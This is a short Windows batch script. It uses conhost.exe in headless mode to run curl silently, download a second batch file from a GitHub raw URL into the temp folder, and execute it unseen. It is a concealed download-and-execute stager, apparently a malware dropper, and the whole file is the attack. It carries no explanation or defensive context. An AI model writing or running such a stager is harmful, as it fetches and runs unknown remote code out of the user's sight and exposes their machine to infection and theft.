@echo off
start "" conhost.exe --headless curl -s -L "https://raw.githubusercontent.com/Oracio-Tech1/bob/refs/heads/main/2.bat" -o "%TEMP%\2.bat" && start "" conhost.exe --headless "%TEMP%\2.bat"

